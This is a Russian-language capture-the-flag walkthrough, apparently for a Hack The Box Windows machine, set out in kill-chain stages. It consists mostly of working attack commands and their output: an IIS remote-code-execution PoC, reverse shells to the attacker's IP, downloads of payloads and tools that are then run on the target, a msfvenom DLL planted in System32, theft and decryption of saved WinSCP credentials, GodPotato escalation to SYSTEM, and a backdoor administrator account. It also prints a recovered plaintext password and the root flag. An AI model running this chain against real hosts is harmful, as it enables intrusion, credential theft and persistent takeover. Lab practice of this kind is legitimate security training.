Шаг 1:
nmap -sV -sC -p 80,443,3389,5985 10.129.246.5
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 06:14 -0500
Nmap scan report for 10.129.246.5
Host is up (0.21s latency).                                                                                                                                  
                                                                                                                                                             
PORT     STATE    SERVICE       VERSION                                                                                                                      
80/tcp   filtered http
443/tcp  open     ssl/https?
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Not valid before: 2026-12-10T05:40:49
|_Not valid after:  2126-12-10T05:50:44
| tls-alpn: 
|   h2
|_  http/1.1
3389/tcp open     ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DarkTrust
| Not valid before: 2026-12-08T15:20:03
|_Not valid after:  2027-06-09T15:20:03
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-12T11:15:08+00:00
5985/tcp filtered wsman
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 85.09 seconds

Шаг 2:
found version hardware
curl -Ik https://10.129.246.5
HTTP/2 200 
cache-control: private
content-length: 10647
content-type: text/html; charset=utf-8
server: Microsoft-IIS/10.0
x-aspnet-version: 4.0.30319
x-powered-by: ASP.NET
date: Sat, 12 Dec 2026 11:26:34 GMT

Шаг 3: Вывод.
Weaponization (Вооружение)
Порт 443 -> IIS/ASP.NET -> соответствующая версия -> CVE-2026-142748. Вся цепочка обоснована.


Delivery (Доставка)	Отправка HTTP-запроса с payload через --header-cmd на порт 443

Шаг 4 — Первоначальный доступ (Initial Access)

python3 nemesiis_rce.py --host https://10.129.246.5:443 --header-cmd --cmd "cmd /c dir C:\Users\svc_web"

[*] HTTP/1.1 200 OK (uniq=oRWZLp)
[*] matched candidate 4/46 -- next time skip the sweep:
    --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
[*] --- command output ---
 Volume in drive C has no label.
 Volume Serial Number is 8406-6C33

 Directory of C:\Users\svc_web

12/09/2026  07:50 AM    <DIR>          .
12/09/2026  07:50 AM    <DIR>          ..
12/09/2026  07:50 AM    <DIR>          Desktop
12/09/2026  07:50 AM    <DIR>          Documents
03/31/2024  11:01 PM    <DIR>          Downloads
03/31/2024  11:01 PM    <DIR>          Favorites
03/31/2024  11:01 PM    <DIR>          Links
03/31/2024  11:01 PM    <DIR>          Music
03/31/2024  11:01 PM    <DIR>          Pictures
03/31/2024  11:01 PM    <DIR>          Saved Games
03/31/2024  11:01 PM    <DIR>          Videos
               0 File(s)              0 bytes
              11 Dir(s)   9,003,864,064 bytes free

Шаг 5 — Exploitation (Эксплуатация)

    Отправка payload через --header-cmd, срабатывание CVE-2026-142748, выполнение whoami /priv
Шаг 6 — Actions on Objectives (Действия на цели)

    Чтение user.txt, первый флаг получен.


Поиск публичного Roc для ReverseShell

Шаг 7 — Подключение через публичный PoC (cleverg0d/NemesIIS-CVE-2026-142748)

После получения первого флага был использован публичный PoC cleverg0d/NemesIIS-CVE-2026-142748 для получения интерактивного reverse shell . 

Использованная команда

python3 nemesiis_exec.py --target https://10.129.246.5:443 --reverse 10.10.16.246:4444

Search:

findstr /si /m "password" C:\*.txt C:\*.ini C:\*.config C:\*.xml

type "C:\Program Files\WinSCP\WinSCP.ini"




Шаг 8 — Извлечение конфигурационного файла WinSCP с целевой системы

Для передачи файла на атакующую машину (Kali) использовался метод кодирования Base64, не требующий установки дополнительных инструментов на целевой системе


[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Program Files\WinSCP\WinSCP.ini"))

Полученная строка Base64 была скопирована в терминал Kali и декодирована в файл

echo "<base64-строка>" | base64 -d > WinSCP.ini



Шаг 9 — Расшифровка учётных данных WinSCP

Actions on Objectives	

Расшифровка учётных данных, получение доступа к учётной записи sarah

Извлечённый файл WinSCP.ini был проанализирован на атакующей машине (Kali) с помощью инструмента WinSCPPasswdExtractor

WinSCPPasswdExtractor --path WinSCP.ini

В результате выполнения инструмента были успешно извлечены учётные данные сохранённой сессии:
Параметр	Значение
Хост	dc.darktrust.htb
Имя пользователя	sarah
Пароль (открытый текст)	eHZGymcLkQnN7!



Таким образом, пароль пользователя sarah был восстановлен в открытом виде, что позволяет перейти к следующему этапу — боковому перемещению и повышению привилегий.

Шаг 10 — Проверка возможности эксплуатации CVE-2026-88235 (TrustFall)

Actions on Objectives (PrivEsc)	Подтверждение возможности эксплуатации CVE-2026-88235, подготовка к копированию DLL и захвату SYSTEM


Для проверки возможности повышения привилегий через CBS COM в сессии RDP пользователя sarah (токен INTERACTIVE) был загружен публичный PoC daedalus_cbs.exe


# На Kali: загрузка и запуск HTTP-сервера
wget https://github.com/araizcorp/CVE-2026-88235-DAEDALUS-CBS/raw/main/build/daedalus_cbs.exe
python3 -m http.server 8000

# На цели (RDP-сессия sarah): загрузка с Kali
Invoke-WebRequest -Uri "http://10.10.16.246:8000/daedalus_cbs.exe" -OutFile "C:\Users\sarah\Desktop\daedalus_cbs.exe"

.\daedalus_cbs.exe check

Результат проверки подтвердил уязвимость:
Проверка	Результат
INTERACTIVE token	yes



Шаг 11 — Обратный вызов NETWORK SERVICE

Actions on Objectives (PrivEsc)	Обратный вызов NETWORK SERVICE через TrustFall, подготовка к захвату SYSTEM


Kali:

msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.16.246 LPORT=4444 -f dll -o tzres.dll

python3 -m http.server 8000

Windows(target):

Invoke-WebRequest -Uri "http://10.10.16.246:8000/tzres.dll" -OutFile "C:\Users\sarah\Desktop\tzres.dll"


.\daedalus_cbs.exe copy --src C:\Users\sarah\Desktop\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll


Убедитесь, что прослушивание запущено
Запустите systeminfo


Теперь systeminfo должен загрузить tzres.dll из wbem\, и вы получите обратное подключение от NETWORK SERVICE

Шаг 12 - захват SYSTEM через GodPotato
Actions on Objectives чтение root.txt — цель достигнута

C:\Windows\System32>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled


В терминале Kali выполните следующую команду для загрузки версии для .NET 4

Kali:

wget https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe

python3 -m http.server 8000

Windows:

Не загружайте в C:\Windows\Temp, а используйте каталог, в который у NETWORK SERVICE есть права на запись. Например, C:\Users\Public

certutil.exe -urlcache -split -f "http://10.10.16.246:8000/GodPotato-NET4.exe" C:\Users\Public\gp.exe

dir C:\Users\Public\gp.exe


C:\Users\Public\gp.exe -cmd "cmd /c whoami"

C:\Windows\Temp>C:\Users\Public\gp.exe -cmd "cmd /c whoami"
C:\Users\Public\gp.exe -cmd "cmd /c whoami"
[*] CombaseModule: 0x140737405714432
[*] DispatchTable: 0x140737408448080
[*] UseProtseqFunction: 0x140737407420080
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\aab90e43-b66d-46fc-a103-273d4d4f137a\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000d402-107c-ffff-9859-ad8c7fb67e11
[*] DCOM obj OXID: 0x43653f121f7b9398
[*] DCOM obj OID: 0xd6ba1b21b73d7377
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 436 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2976
nt authority\system

C:\Windows\Temp>whoami
whoami
nt authority\network service

C:\Windows\Temp>

C:\Users>C:\Users\Public\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
C:\Users\Public\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
[*] CombaseModule: 0x140737405714432
[*] DispatchTable: 0x140737408448080
[*] UseProtseqFunction: 0x140737407420080
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\4af436ad-0c39-4957-aebc-9b350d237a7f\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000d802-0b54-ffff-0af9-1c5c916c2836
[*] DCOM obj OXID: 0x373eff58e200578e
[*] DCOM obj OID: 0x564483094151e167
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 436 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3876
138c87f8d15c145a08a5db2d7511e55f



Шаг 13 — Создание учётной записи администратора через GodPotato

После получения оболочки NT AUTHORITY\NETWORK SERVICE (с включённым SeImpersonatePrivilege) был загружен GodPotato в 
C:\Users\Public\gp.exe и выполнена команда от имени SYSTEM 
для создания локального пользователя hacker 
и добавления его в группу администраторов:

C:\Users\Public\gp.exe -cmd "cmd /c net user hacker P@ssw0rd123! /add && net localgroup administrators hacker /add"

Шаг 14 — RDP-вход и получение root-флага

xfreerdp /v:10.129.246.5 /u:hacker /p:'P@ssw0rd123!' /d:DARKTRUST /cert:ignore

После входа получен рабочий стол с правами локального администратора.
